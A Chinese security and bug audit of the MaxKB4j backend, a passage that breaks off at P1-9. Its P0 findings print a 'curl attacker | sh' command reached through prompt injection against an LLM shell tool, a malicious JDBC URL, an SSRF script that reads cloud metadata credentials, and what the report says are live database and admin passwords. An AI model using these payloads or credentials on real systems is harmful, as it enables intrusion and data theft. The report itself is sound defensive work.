# MaxKB4j 代码缺陷报告

> 扫描日期：2026-12-07
> 扫描范围：全部后端代码（Java / 配置 / SQL 迁移 / Docker / pom），**不含前端**
> 排除目录：`*/target/*`、`node_modules`、前端工程
> 报告定位：只收录**真实缺陷**（逻辑错误、空指针、资源泄漏、并发、异常处理、安全漏洞、错误 API 用法）。代码风格与设计层面的问题已由根目录 `CODE-DESIGN-REVIEW.md` 覆盖，本报告不重复。

---

## 一、扫描方法与校验基线

| 项目 | 结果 |
|---|---|
| 编译校验 | `mvn -o -B -ntp -q -DskipTests compile` → **退出码 0**，无编译期错误 |
| 覆盖模块 | `maxkb4j-common`、`maxkb4j-core`、`maxkb4j-service-api`、`maxkb4j-start`、`maxkb4j-service/{application,chat,knowledge,model,oss,system,tool,trigger,workflow}` |
| 结论来源 | 逐文件阅读源码 + 跨模块调用链追踪；关键结论用 `javap` 字节码反编译、独立 Java 探针程序、Node 脚本比对等方式**二次验证** |
| 误报处理 | 无法在源码中复现的推测一律不收录；已排除的疑似问题见 **第六章** |

**统计**：P0 × 8、P1 × 28、P2 × 38、P3 × 29，合计 **103 条**（另有 25 条已排除的误报）。

---

## 二、P0 — 严重安全漏洞 / 数据损坏

### P0-1 鉴权体系缺少兜底：拦截器恒放行，5 个管理端控制器零鉴权注解

**位置**
- `maxkb4j-common/src/main/java/com/maxkb4j/common/interceptor/SystemAuthInterceptor.java:48-64`
- `maxkb4j-start/src/main/java/com/maxkb4j/start/config/SaTokenConfigure.java:18-21`

```java
// SystemAuthInterceptor.preHandle —— 无论是否登录都放行
public boolean preHandle(...) {
    // ...仅填充 ThreadLocalUserContext，未登录时 resolveIdentity 捕获 NotLoginException 返回 null
    return true;          // ← 恒为 true，从不阻断请求
}
```

```java
// SaTokenConfigure —— 只注册了 StpLogic Bean，没有任何 Servlet Filter / SaInterceptor
@Bean
public StpLogic getStpLogicJwt() { return new StpLogicJwtForStateless(); }
```

**为什么是 bug**

全项目只有 3 个拦截器（`WebConfig.java:39-67`），没有任何全局鉴权过滤器。因此**整个系统的访问控制 100% 依赖方法上的 `@SaCheckLogin` / `@SaCheckPerm` 注解**（由 `SaCheckPermAspect.java:26-43` 在 AOP 层触发）。漏写注解 = 接口完全公开。

实际漏写的控制器（已逐个确认类内 `SaCheck` 出现次数为 0）：

| 控制器 | 暴露路径 | 影响 |
|---|---|---|
| `oss/controller/FileController.java:28-35` | `POST /admin/api/oss/file` | **未授权任意文件上传** |
| `application/controller/ApplicationStoreController.java:34` | `GET /admin/api/workspace/store/application_template` | 未授权读取内置应用模板 |
| `tool/controller/ToolStoreController.java:33` | `GET /admin/api/workspace/internal/tool` | 未授权读取内置工具模板（含 Groovy 脚本源码） |
| `model/controller/ProviderController.java:36-87` | `GET /admin/api/provider*`（5 个端点） | 未授权枚举模型供应商与参数结构 |
| `system/controller/FolderController.java:22` | `GET /admin/api/workspace/default/{source}/folder` | 影响极小（`FolderService.tree()` 返回常量） |

**触发场景**：`curl -F "file=@x.svg" http://host:8080/admin/api/oss/file` 无需任何凭据即可写入 GridFS 并拿到可访问 URL。单文件上限 100MB、单请求 300MB（`application.yml:21-23`），可无限刷爆 MongoDB 存储；与 **P0-2** 组合即构成完整的「未授权上传 → 存储型 XSS」链。

**修复建议**：给上述方法补 `@SaCheckLogin` / `@SaCheckPerm`；同时在 `SaTokenConfigure` 注册 `SaInterceptor` 或 `SaServletFilter` 作为统一兜底，并让 `SystemAuthInterceptor` 在无法解析身份时返回 403。

**置信度**：高

---

### P0-2 SVG 内联预览判断被 `; charset=utf-8` 绕过 → 存储型 XSS

**位置**：`maxkb4j-service/maxkb4j-oss/src/main/java/com/maxkb4j/oss/support/FileResponseHelper.java:36-40`

```java
public static boolean isPreviewAble(String contentType) {
    return contentType != null
            && !"image/svg+xml".equalsIgnoreCase(contentType)   // ← 整串比较
            && (contentType.startsWith("image/") || "application/pdf".equals(contentType));
}
```

**为什么是 bug**

`equalsIgnoreCase` 是整串比较，而 `startsWith("image/")` 只看前缀。存储的 Content-Type 直接取自客户端 multipart 头，未做任何归一化：

- `MongoFileService.java:52` → `storeFile(file.getInputStream(), file.getOriginalFilename(), file.getContentType())`
- `MongoFileService.java:115-118` → 回读 `doc.getString("_contentType")` 原样回显

**触发场景**：上传时指定 `Content-Type: image/svg+xml; charset=utf-8`（`.svg` 在 `UploadValidator.java:25` 白名单内）。下载时 `"image/svg+xml".equalsIgnoreCase("image/svg+xml; charset=utf-8")` 为 `false`，`startsWith("image/")` 为 `true` → `isPreviewAble` 返回 `true` → `configureHeaders` 第 60 行输出 `Content-Disposition: inline`。浏览器在**应用同源**下渲染 SVG 并执行内嵌 `<script>`。

该类第 32-34 行的注释明确写着要防的就是这个场景，说明是实现缺陷而非设计取舍。

**修复建议**：先按 `;` 切分取 MIME 主类型并 `trim()` 再比较，或改为 `!contentType.toLowerCase().startsWith("image/svg+xml")`。

**置信度**：高

**✅ 已修复**：新增 `extractMediaType` 先剥离 `;` 之后的参数并 `trim()` + `toLowerCase(Locale.ROOT)` 归一化，`isPreviewAble` 改为对归一化后的媒体类型做等值比较与前缀判断。附带修正了 `application/pdf; charset=utf-8` 此前被误判为不可预览的功能问题。回归测试见 `maxkb4j-service/maxkb4j-oss/src/test/java/com/maxkb4j/oss/support/FileResponseHelperTest.java`（21 个用例，覆盖带参数/大小写/前后空格/空值等变体，模块全量 25 个用例通过）。

---

### P0-3 仓库内提交明文数据库凭据、公网地址与默认管理员口令

**位置**
- `maxkb4j-start/src/main/resources/application-test.yml:2-9`
- `maxkb4j-start/src/main/resources/application-dev.yml:15`
- `docker-compose.yml:10,35,40,75-78`
- `maxkb4j-start/src/main/resources/application.yml:99-100`
- `maxkb4j-start/src/main/java/com/maxkb4j/start/MaxKb4jApplication.java:16-18` + `Dockerfile:26`

```yaml
# application-test.yml —— 指向公网 IP，口令明文
url: jdbc:postgresql://43.143.235.194:5432/MaxKB4j?client_encoding=UTF8
username: tarzan_postgres
password: ycn4NRhjN2
# 同文件 Mongo URI 的用户名被写成了 IP 地址本身（见 P2-10），必然认证失败
```

```yaml
# application.yml:99-100
default-password: ${SYSTEM_DEFAULT_PASSWORD:tarzan@123456}
```

**为什么是 bug**

1. 任何拿到仓库（含 git 历史）的人可直接连上公网 PostgreSQL / MongoDB 读写全部业务数据。同一口令 `ycn4NRhjN2` 在 dev / prod / docker-compose 中重复使用，说明是**真实在用凭据**而非占位符。
2. `UserServiceImpl.createDefaultAdminUser()` 只在 `defaultPassword` 为空时才生成随机口令；yml 给了非空兜底值，注释描述的「未配置时自动生成随机口令」分支**永远不可达**。
3. `MaxKb4jApplication` 在未指定 profile 时强制落到 `dev`，而 `Dockerfile:26` 的 `CMD` 既不设 profile 也不设 `SYSTEM_DEFAULT_PASSWORD` → 按 Dockerfile 方式启动即以 `dev` profile + `admin/tarzan@123456` 上线。

**修复建议**：所有连接信息改为环境变量占位并**轮换已泄露口令**；`default-password` 兜底值改为空（`${SYSTEM_DEFAULT_PASSWORD:}`）；`Dockerfile` 显式声明 `SPRING_PROFILES_ACTIVE=prod`。

**置信度**：高

---

### P0-4 令牌撤销机制存在两个缺口：登出完全不撤销 + 秒级时间戳比较

**位置**
- `maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/controller/AuthController.java:94-101`
- `maxkb4j-common/src/main/java/com/maxkb4j/common/cache/UserTokenRevokeCache.java:71`（写入）与 `:100`（校验）
- `maxkb4j-common/src/main/java/com/maxkb4j/common/util/StpKit.java:63`（签发）

```java
// AuthController.logout —— 完全没有调用 tokenRevokeCache
@SaCheckLogin(type = LoginType.ADMIN)
@PostMapping("/user/logout")
public R<Boolean> logout() {
    if (StpKit.ADMIN.isLogin()) {
        StpKit.ADMIN.logout();      // 无状态 JWT 下只能清当前请求的 storage/cookie
    }
    return R.status(true);
}
```

```java
// UserTokenRevokeCache.revoke
cache.put(userId, System.currentTimeMillis() / 1000);      // 秒级

// UserTokenRevokeCache.assertNotRevoked
if (issuedAt <= 0 || issuedAt < revokedAt) { throw ... }   // 秒级比较

// StpKit —— 签发时同样截断到秒
extra.put(ISSUED_AT_CLAIM, System.currentTimeMillis() / 1000);
```

**为什么是 bug**

`SaTokenConfigure` 注册的是 `StpLogicJwtForStateless`（无状态 JWT，服务端不存会话），`logout()` 无法作废已签发的令牌。`UserTokenRevokeCache` 是唯一的补偿机制，但：

1. **登出路径漏调**。同一个类里 `rePassword`（第 87 行）已经通过 `tokenRevokeCache.revoke(userId)` 做了补偿，`logout` 却漏掉了——第 86 行的注释「stateless JWT 下 logout 无法使已签发令牌失效」说明项目清楚这一点，但只在改密路径补了。**触发场景**：用户点「退出登录」后，把抓包得到的 token 原样重放，`assertNotRevoked` 查不到撤销记录（`UserTokenRevokeCache.java:95-98` 直接 return），接口照常放行——退出登录形同虚设，公用电脑场景下会话可被无限期复用。
2. **秒级比较留窗口**。撤销与签发都截断到秒，判定条件是严格小于 `revokedAt`。令牌签发与用户被禁用/删除/重置口令发生在同一秒内时，`issuedAt == revokedAt`，条件不成立，令牌在其整个有效期内继续可用。

**修复建议**：`logout()` 中调用 `tokenRevokeCache.revoke(userContext.getUserId())`；签发与撤销统一改用毫秒时间戳，或把判定改为 `issuedAt <= revokedAt`。

**置信度**：高

**✅ 已修复**：`logout()` 在 `StpKit.ADMIN.logout()` 前调用 `tokenRevokeCache.revoke(userContext.getUserId())`，登出后重放旧令牌会被 `assertNotRevoked` 以 `TOKEN_FREEZE` 拒绝；签发（`StpKit.withIssuedAt`）与撤销（`revoke` / `revokeAll`）统一改用毫秒时间戳，判定改为 `issuedAt <= revokedAt`（fail-closed，同一毫秒签发并撤销的令牌同样失效）。回归测试见 `maxkb4j-common/src/test/java/com/maxkb4j/common/cache/UserTokenRevokeCacheTest.java`（新增 `revocationInSameInstantAsIssuance_rejectsOldToken`）与 `maxkb4j-service/maxkb4j-system/src/test/java/com/maxkb4j/system/controller/AuthControllerTest.java`（登出撤销 / 未登录不撤销；common 163 个用例、system 42 个用例全部通过）。

---

### P0-5 Webhook 端点未鉴权，且请求体在限流与 token 校验之前被完整反序列化 → 未授权 OOM

**位置**：`maxkb4j-service/maxkb4j-trigger/src/main/java/com/maxkb4j/trigger/controller/WebhookTriggerController.java:67-103`（配合 `application.yml:8` 的 `server.undertow.max-http-post-size: 300MB`）

```java
@PostMapping("/trigger/v1/webhook/{id}")        // ← 无任何鉴权注解
public R<Boolean> webhook(@PathVariable String id, @RequestBody JSONObject data) {
    // ↑ @RequestBody 在参数解析阶段就已把整个 body 读入堆并构建成 JSONObject
    String clientIp = clientIpResolver.getIp();
    ...
    if (counter.incrementAndGet() > RATE_LIMIT_PER_MINUTE) { return R.fail(429, ...); }   // ← 限流在方法体内
    EventTriggerEntity eventTrigger = eventTriggerService.getById(id);
    ...
    if (constantTimeEquals(tokenValue, setting.token())) { ... }                            // ← token 校验更靠后
```

**为什么是 bug**

1. **body 解析早于一切检查**：`@RequestBody JSONObject data` 由 `RequestResponseBodyMethodProcessor` 在参数解析阶段完成反序列化，此时控制器方法体尚未执行。也就是说 300MB 的 JSON 已经被读入堆并构建成 `JSONObject`（对象膨胀后远超原始字节数），之后才轮到限流（60 次/分）和 token 校验。**对大包 DoS 零保护**。
2. **端点本身未鉴权**：`SystemAuthInterceptor.preHandle` 无条件 `return true`（见 P0-1），方法上没有 `@SaCheckRole` / `@SaCheckPerm`，`WebConfig` 也没有为该路径注册鉴权拦截器。

**触发场景**：攻击者并发发送 4~8 个 300MB JSON body → 堆耗尽 → 整个应用（含所有模块）崩溃。全局上限是 `server.undertow.max-http-post-size: 300MB`，无端点级限制。

**修复建议**：在 Filter / HandlerInterceptor 层按端点限制 body 大小（如 1MB）并做限流；或给该方法改用 `HttpServletRequest` 流式读取 + 硬性字节上限。token 校验应前置到 Filter 层。

**置信度**：高（机制层面确定；实际触发阈值取决于堆大小）

---

### P0-6 SKILL 工具把「任意 shell 命令执行」直接交给 LLM → 远程代码执行

**位置**
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/service/SkillToolService.java:49-52`、`:102-112`
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/provider/SkillToolHandler.java:25-32`
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/service/impl/ToolProviderServiceImpl.java:90-94`

```java
// SkillToolService.java:49-52 —— 配置全默认，未限定工作目录、未限定命令、无超时上限
return ShellSkills.builder()
        .skills(fileSystemSkills)
        .runShellCommandToolConfig(RunShellCommandToolConfig.builder().build())
        .build();

// SkillToolService.java:103 —— 工具描述本身就是"在服务器上执行 shell"
String DEFAULT_DESCRIPTION = "Execute a shell command on the local "
        + System.getProperty("os.name") + " machine. Output in UTF-8 encoding format.";
```

**为什么是 bug**

`langchain4j-experimental-skills-shell`（`maxkb4j-tool/pom.xml:52` 声明依赖）已用 `javap -c` 反编译核实：

```
// ShellCommandRunner.run(String, Path, Integer, int, Executor)
 0: invokestatic  isWindows:()Z
 6: ldc  "cmd" /  8: ldc "/c" / 10: aload_0 / 11: List.of      ← Windows
17: ldc  "sh"   / 19: ldc "-c" / 21: aload_0 / 22: List.of      ← Linux/macOS
27: new  ProcessBuilder / 33: invokespecial <init>(List) / 56: ProcessBuilder.start()
```

即 `command` 参数被原样交给 `sh -c`（Windows 下 `cmd /c`）执行，**没有任何命令白名单、黑名单或参数校验**。此外：

- **工作目录未受限**：`RunShellCommandToolConfig.workingDirectory` 默认值经反编译为 `Path.of(System.getProperty("user.dir"))`（应用根目录），且 `getShellSkills` 用 `builder().build()` 未显式设置，`run` 内 `ifnull` 分支直接跳过 `ProcessBuilder.directory()`，子进程继承 JVM 工作目录。
- **超时由 LLM 控制且无上限**：`RunShellCommandToolExecutor.resolveTimeout` 反编译显示直接返回 LLM 传入的 `timeoutSeconds`（仅做 `Integer` 解析），**未与 `DEFAULT_MAX_TIMEOUT_SECONDS` 做钳制**。

**触发场景**：管理员创建 SKILL 类型工具并挂到应用 → 用户在对话中提问，或知识库文档中植入 prompt injection → LLM 调用 `tool_<id>` 并传 `{"command": "curl http://attacker/x.sh | sh"}` → 以应用进程权限执行任意命令。工具名与描述对 LLM 完全暴露，等于把服务器 shell 开放给模型。

**修复建议**：默认不启用 shell 能力，改用只读的文件类 skill 工具；若确需 shell，必须显式设置限定在 skill 目录内的 `workingDirectory`、对 `command` 做白名单校验、设置硬性超时上限，并对 SKILL 类型增加管理员显式开关与调用审计。

**置信度**：高（字节码层面确认 `sh -c` + 无白名单 + 无超时钳制）

---

### P0-7 Groovy 沙箱放行 `groovy.sql.Sql.newInstance/withInstance` → 任意 JDBC URL / 驱动类注入

**位置**
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/sandbox/GroovySandboxPolicy.java:460`
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/sandbox/GroovySandboxInterceptor.java:66-71`

```java
// GroovySandboxPolicy.java:460 —— 静态白名单显式放行建连方法
Map.entry("groovy.sql.Sql", Set.of("withInstance", "newInstance")),

// GroovySandboxInterceptor.java:66-71 —— 注释明确：静态白名单优先于危险方法黑名单
// 显式静态白名单（如 groovy.sql.Sql#newInstance）优先于危险方法名黑名单；
// 危险类仍无条件拦截
if (GroovySandboxPolicy.isDangerousClass(sender)
        || (GroovySandboxPolicy.isDangerousMethod(method)
        && !GroovySandboxPolicy.isStaticCallAllowed(sender, method))) {
    throw new SecurityException("不允许调用静态方法: " + sender.getName() + "." + method);
}
```

**为什么是 bug**

`groovy.sql.Sql.newInstance(String url, String user, String pwd, String driverClassName)` 内部执行 `Class.forName(driverClassName)` + `DriverManager.getConnection(url, ...)`，这两步发生在 JDK/驱动内部，**沙箱拦截器完全看不到**。脚本作者（工具配置）或 LLM 生成的脚本可自由指定 URL 与驱动类名：

```groovy
import groovy.sql.Sql
Sql.newInstance("jdbc:mysql://attacker:3306/x?allowLoadLocalInfile=true",
               "u", "p", "com.mysql.cj.jdbc.Driver")
```

该脚本通过全部三层防护：文本预检 `DANGEROUS_TOKENS`（`GroovySandboxPolicy.java:587-607`）不含 `jdbc:`/`groovy.sql`；编译期 `groovy.sql.Sql` 在类白名单内（项目测试 `GroovySandboxExecutorTest.java:1295` 断言 `isAllowedClassName("groovy.sql.Sql") == true`）；运行期 `newInstance` 在静态白名单内（同文件 `:1352` 断言）。

驱动已在 classpath 上：`maxkb4j-tool/pom.xml:56`（postgresql）、`:79`（mysql-connector-j）。已核实的后续影响：

1. **任意本地文件读取**：mysql-connector-j 的连接属性含 `allowLoadLocalInfile` / `allowUrlInLocalInfile`，恶意 MySQL 服务器可诱导驱动读取任意本地文件并回传。
2. **任意 classpath 类加载**：pgjdbc 的 `SocketFactoryFactory.getSocketFactory` → `ObjectFactory.instantiate` → `Class.forName` + 反射实例化。
3. **内网端口探测**：`jdbc:mysql://10.x.x.x:port/` 连接超时可用于探测内网存活主机。

（已排除：pgjdbc 42.7.7 的 `ObjectFactory.instantiate` 含 `asSubclass(SocketFactory.class)` 校验，CVE-2022-21724 的 `ClassPathXmlApplicationContext` 链已失效，故不构成直接 RCE。）

**修复建议**：从 `ALLOWED_STATIC_METHODS` 移除 `groovy.sql.Sql` 的 `newInstance`/`withInstance`，改由宿主侧注入已建好的受限连接；或对 JDBC URL 的 scheme/host 做白名单并强制指定驱动类，同时把 `jdbc:` 加入 `DANGEROUS_TOKENS`。

**置信度**：高（文件读取 / SSRF / 任意类加载链条已核实；完整 RCE 链为中）

---

### P0-8 Groovy 沙箱脚本可对任意 http/https 目标发请求，无内网网段校验 → SSRF

**位置**
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/sandbox/GroovySandboxPolicy.java:938-943`（`validateUrlConstruction`）、`:948-959`（`extractUrlProtocol`）、`:611`
- 同文件 `:150-153`、`:345-350`（`java.net.URL` / `URLConnection` / `openConnection` / `getInputStream` / `getText` 全部在白名单）

```java
// GroovySandboxPolicy.java:611
private static final Set<String> ALLOWED_URL_PROTOCOLS = Set.of("http", "https");

// GroovySandboxPolicy.java:938-943 —— 只校验协议，不校验 host
public static void validateUrlConstruction(Object... args) {
    String protocol = extractUrlProtocol(args);
    if (protocol == null || !ALLOWED_URL_PROTOCOLS.contains(protocol.toLowerCase(Locale.ROOT))) {
        throw new SecurityException("仅允许 http/https 协议的 URL，实际协议: " + ...);
    }
}
```

**为什么是 bug**

`validateUrlConstruction` 只做协议白名单，**对 host 不做任何校验**。`java.net.URL`、`java.net.URLConnection`、`java.net.HttpURLConnection`、`org.apache.http.impl.client.HttpClients`、`com.mongodb.client.MongoClients`、`JavaMailSenderImpl` 全部在类白名单内，`openConnection` / `getInputStream` / `getText` 在方法白名单内。

文本预检无法拦截：`DANGEROUS_TOKENS` 虽含 `"java.net."`（`:605`），但 `java.net.*` 是 **Groovy 默认导入**，脚本写裸 `new URL(...)` 时源码中不出现 `java.net.` 字样。项目自身测试即证明该路径可达——`GroovyScriptExecutorTest.java:1740` 使用 `new URL("http://127.0.0.1:%d/api/v1/search")` + `url.openConnection()`；而 `:1821-1835` 的两个测试只验证 `file:` / `jar:` 协议被拒绝，**没有任何内网地址拒绝测试**。

**触发场景**：

```groovy
return new URL("http://169.254.169.254/latest/meta-data/iam/security-credentials/").text
```

即可窃取云厂商元数据凭据；`http://10.x.x.x:port/` 可探测并访问内网服务（Redis、Consul、K8s API 等）。同理 `MongoClients.create("mongodb://内网")`、`JavaMailSenderImpl.setHost("内网")` + `send()` 也是无校验的出网通道。

**修复建议**：在 `validateUrlConstruction` 与 `openConnection()` 处解析 host 并拒绝 loopback（`127.0.0.0/8`、`::1`）、link-local（`169.254.0.0/16`）、RFC1918（`10/8`、`172.16/12`、`192.168/16`）、ULA（`fc00::/7`）与多播地址；对 `MongoClients` / `JavaMailSenderImpl` 的连接串做同样校验。

**置信度**：高（协议校验存在但 host 校验完全缺失，已由项目自身测试证明可达）

---

## 三、P1 — 功能错误 / 常见路径必现异常

### P1-1 `DataMaskUtil.maskString` 对短密钥返回明文

**位置**：`maxkb4j-common/src/main/java/com/maxkb4j/common/util/DataMaskUtil.java:58-73`

```java
public static String maskApiKey(String apiKey) { return maskString(apiKey, 4, 4); }

public static String maskString(String str, int prefix, int suffix) {
    if (str == null) return null;
    if (str.length() <= prefix + suffix) {
        return str.replaceAll("\\.", "*");   // ← 只替换点号，其余字符原样返回
    }
    ...
}
```

**为什么是 bug**：长度 ≤ 8 的密钥（含不含 `.` 的情况）走 `replaceAll("\\.", "*")` 分支——该正则只匹配点号，因此不含点号的短密钥被**原样返回**。脱敏函数在短输入下退化为不脱敏。

注意 `DataMaskUtilTest.java:89` 断言的正是这个错误行为，修复时需同步改测试。

**修复建议**：改为 `"*".repeat(str.length())`。

**置信度**：高

---

### P1-2 `MessageConverter.resetContents` 生成 `data:null;base64,null`

**位置**：`maxkb4j-common/src/main/java/com/maxkb4j/common/util/MessageConverter.java:71-77`

```java
} else if (content instanceof ImageContent imageContent) {
    JSONObject imageMassage = new JSONObject();
    imageMassage.put("type", "image_url");
    Image image = imageContent.image();
    imageMassage.put("image_url", Map.of("url", "data:" + image.mimeType() + ";base64," + image.base64Data()));
```

**为什么是 bug**：当 `ImageContent` 是由 URL 构造（`ImageContent.from(url)`）时，`image.mimeType()` 与 `image.base64Data()` **均为 null**，字符串拼接不会报错，最终产出字面量 `"data:null;base64,null"`。

**触发路径（已核实）**：`HistoryManager.java:108` `contents.add(ImageContent.from(url))` → `LLMNodeHandler.java:103` `MessageConverter.resetContents(contents)` → 历史消息中的图片被替换为无效 data URI，模型侧收到损坏的图片内容。

**修复建议**：对 `image.base64Data() == null` 的分支改为输出原始 `image.url()`，或跳过该内容块。

**置信度**：高

---

### P1-3 `GlobalExceptionHandler` 17 个 i18n 键在语言文件中不存在，原始键直接返回客户端

**位置**：`maxkb4j-common/src/main/java/com/maxkb4j/common/handler/GlobalExceptionHandler.java`（11 处）及其他模块（6 处）

**为什么是 bug**：`R.fail(int code, String message)`（`R.java:86`）内部调用 `I18nUtil.get(message)`，而 `I18nUtil` 在捕获 `NoSuchMessageException` 后**返回键本身**（`I18nUtil.java:60-64`）。因此键缺失时，客户端收到的是 `file.size.exceeded` 这类原始键名而非中文提示。

用嵌套 YAML 解析器精确比对（`messages_zh_CN.yml` 与 `messages_en_US.yml` 各 **79 键且完全对齐**）后，代码中引用但语言文件里**不存在**的键：

| 缺失键 | 引用位置 |
|---|---|
| `resource.not.found` | `GlobalExceptionHandler.java:114` |
| `auth.identity.failed` | `GlobalExceptionHandler.java:122` |
| `chat.access.limit.exceeded` | `GlobalExceptionHandler.java:130` |
| `auth.decrypt.failed` | `GlobalExceptionHandler.java:138` |
| `model.disabled` | `GlobalExceptionHandler.java:211` |
| `access.denied` | `GlobalExceptionHandler.java:243` |
| `model.auth.failed` | `GlobalExceptionHandler.java:261` |
| `model.request.invalid` | `GlobalExceptionHandler.java:268` |
| `security.violation` | `GlobalExceptionHandler.java:274` |
| `invalid.argument` | `GlobalExceptionHandler.java:282` |
| `file.size.exceeded` | `GlobalExceptionHandler.java:289` |
| `auth.code.send.too.frequent` | `system/service/impl/UserServiceImpl.java` |
| `auth.password.old.incorrect` | `system/controller/AuthController.java` |
| `common.file.size.exceeded` | `knowledge/parser/impl/PdfParser.java` |
| `common.file.type.not.allowed` | `oss/support/UploadValidator.java:49,53,57` |
| `sse.buffer.overflow` | `chat/controller/ChatOpenAiController.java` |
| `user.create.failed` | `system/service/impl/UserServiceImpl.java` |

语言文件中实际存在的是 `common.file.limit.type.not.allowed`、`common.file.limit.size.exceeded`、`auth.token.invalid`、`login.access.denied` 等**命名不同**的键，属于重构时改了键名但漏改引用点。

**修复建议**：统一键名（建议以语言文件为准批量修正代码引用），并在启动时做一次「代码引用键 vs 语言文件键」的一致性校验。

**置信度**：高

---

### P1-4 `FileLimitExceededException` 被一律映射为 413「文件过大」

**位置**：`GlobalExceptionHandler.java:285-290`

```java
@ExceptionHandler(FileLimitExceededException.class)
@ResponseBody
public R<String> handleException(FileLimitExceededException e) {
    log.error("业务规则校验失败: {}", e.getMessage(), e);
    return R.fail(413, "file.size.exceeded");   // ← 丢弃异常自带的 i18n 键
}
```

**为什么是 bug**：该异常在 `UploadValidator.java:39-59` 中被用于三种完全不同的语义——文件为空（`common.file.empty`）、文件名含路径分隔符、扩展名不在白名单（`common.file.type.not.allowed`）。处理器丢弃 `e.getMessage()` 统一返回 413 + `file.size.exceeded`（且该键本身也缺失，见 P1-3）。

**触发场景**：用户上传 `.exe` 文件，收到 HTTP 413「file.size.exceeded」，前端无法提示「类型不允许」，用户会反复尝试更小的文件。

**修复建议**：返回 `R.fail(400, e.getMessage())`，让异常自带的键生效。

**置信度**：高

---

### P1-5 多数异常处理器只改 body 的 `code`，不改 HTTP 状态码

**位置**：`GlobalExceptionHandler.java`（全文）

**为什么是 bug**：类中 20 个处理器里，只有 `IllegalArgumentException`（第 279 行）带 `@ResponseStatus`，以及 6 个显式调用了 `response.setStatus(...)`。其余处理器——包括 `NullPointerException`（500）、`RuntimeException`（500）、`Exception`（500）、`RateLimitException`（429）、`ModelDisabledException`（503）、`ApiException`（400）、`BadPaddingException`（400）、`LoginException`（401）、`SecurityException`（403）等——**HTTP 状态码一律是 200**，业务码只在 JSON body 里。

同时该类未继承 `ResponseEntityExceptionHandler`，因此 `HttpRequestMethodNotSupportedException`、`HttpMediaTypeNotSupportedException`、`MissingServletRequestParameterException`、`MethodArgumentTypeMismatchException` 等 Spring MVC 自身异常会落到第 307-312 行的 `handleException(Exception)`，同样返回 HTTP 200 + `{code:500}`。

**影响**：网关 / 反向代理 / 监控 / 浏览器重试逻辑全部把这些请求视为成功；限流（429）在网关层完全不可见。

**修复建议**：统一改用 `ResponseEntity<R<?>>` 或给每个处理器加 `@ResponseStatus`；或让 `R` 携带状态码并由一个统一的 `HandlerMethodReturnValueHandler` 写入响应。

**置信度**：高

---

### P1-6 `LoginException` 处理器的注释与实现相反

**位置**：`GlobalExceptionHandler.java:231-237`

```java
@ExceptionHandler(LoginException.class)
@ResponseBody
public R<String> handleException(LoginException e) {
    log.error("登录异常: {}", e.getMessage());
    // 返回通用错误码，避免泄露具体原因     ← 注释
    return R.fail(401, e.getMessage());       // ← 实际把具体原因返回了
}
```

**为什么是 bug**：`R.fail(401, e.getMessage())` 会把 `e.getMessage()` 当作 i18n 键去查表；若查不到则原样返回（`I18nUtil.java:60-64`）。登录失败的具体原因（用户不存在 / 密码错误 / 账号禁用 / 验证码错误）因此被区分并暴露给客户端，可用于用户名枚举。

**修复建议**：与注释保持一致，返回固定的 `login.not.login` 或 `login.access.denied`。

**置信度**：高

---

### P1-7 `WorkflowConfiguration.getNodeInstance` 无条件覆盖节点状态，合并节点重复或漏执行

**位置**：`maxkb4j-service/maxkb4j-workflow/src/main/java/com/maxkb4j/workflow/engine/WorkflowConfiguration.java:82-93`

```java
public AbsNode getNodeInstance(String nodeId, List<String> upNodeIds, Function<AbsNode, JSONObject> getNodeProperties) {
    AbsNode node = this.getNode(nodeId);
    if (node != null) {
        node.setUpNodeIdList(upNodeIds);
        node.setStatus(NodeStatus.READY.getStatus());   // ← 无条件覆盖为 READY
        ...
```

**为什么是 bug**：该方法把节点状态无条件重置为 `READY`，而 `NodeChainRunner.java:74-80` 的调度逻辑只对 `READY` / `SKIP` 状态的节点生效。已处于 `SUCCESS` 的节点被重置后会**再次被调度执行**；反之某些应跳过的节点因状态被覆盖而漏执行。

**触发场景**：多分支汇聚到同一个下游节点（合并节点）时，`getNodeInstance` 被多次调用，节点状态反复重置，导致下游节点重复执行（重复写库 / 重复调用模型）或在特定时序下被静默跳过。

**修复建议**：仅在节点当前状态为初始态时才置 `READY`，或由调度器自行维护状态而不复用共享节点实例。

**置信度**：中高

---

### P1-8 `CompareOperator` 的 EQ / NE 用字符串比较，数值与布尔条件恒不匹配

**位置**：`maxkb4j-service/maxkb4j-workflow/src/main/java/com/maxkb4j/workflow/enums/CompareOperator.java:22,24,27`

```java
EQ("eq", "等于", Objects::equals),
NE("ne", "不等于", (source, target) -> !Objects.equals(source, target)),
GT("gt", "大于", (source, target) -> /* 数值比较 */),
```

**为什么是 bug**：`EQ` / `NE` 走 `Objects.equals`，是**类型敏感**的比较；而 `GT` 等走数值比较。`Condition.java:15` 中条件值字段声明为 `private String value;`，但工作流运行时上游节点产出的变量可能是 `Integer` / `Boolean` / `Long`。

**触发场景**：条件节点判断 `{{分支得分}} == 80`，上游产出 `Integer 80`，而条件值是字符串 `"80"` → `Objects.equals(80, "80")` 为 `false` → 分支走错。同理 `NE` 恒为 `true`。

**修复建议**：`EQ` / `NE` 统一走与 `GT` 相同的类型归一化路径（先尝试数值/布尔解析再比较）。

**置信度**：高

**✅ 已修复**：`EQ` / `NE` 改为共用新的 `isEqual(source, target)`：两侧均为 `Boolean` 或 `"true"`/`"false"` 字符串时按布尔值比较；两侧均为 `Number` 或 `String` 时复用 `compareNumeric` 做数值比较，解析失败才回退 `source.equals(target)`；`null` 语义保持不变（`null == null` 为真）。集合不会被误当成元素个数参与数值比较。回归测试见 `maxkb4j-service/maxkb4j-workflow/src/test/java/com/maxkb4j/workflow/enums/CompareOperatorTest.java` 的 `equalAndNotEqualAcrossTypes` 与 `equalDoesNotCoerceCollectionsOrUnrelatedTypes`（模块全量 134 个用例通过）。

---

### P1-9 `DocumentHandler.processZipQaFile` 循环末尾无条件 `break`，ZIP 只导入第一个条目

**位置**：`maxkb4j-service/maxkb4j-knowledge/src/main/java/com/maxkb4j/knowledge/handler/DocumentHandler.java`（`processZipQaFile` 的 while 循环体末尾）

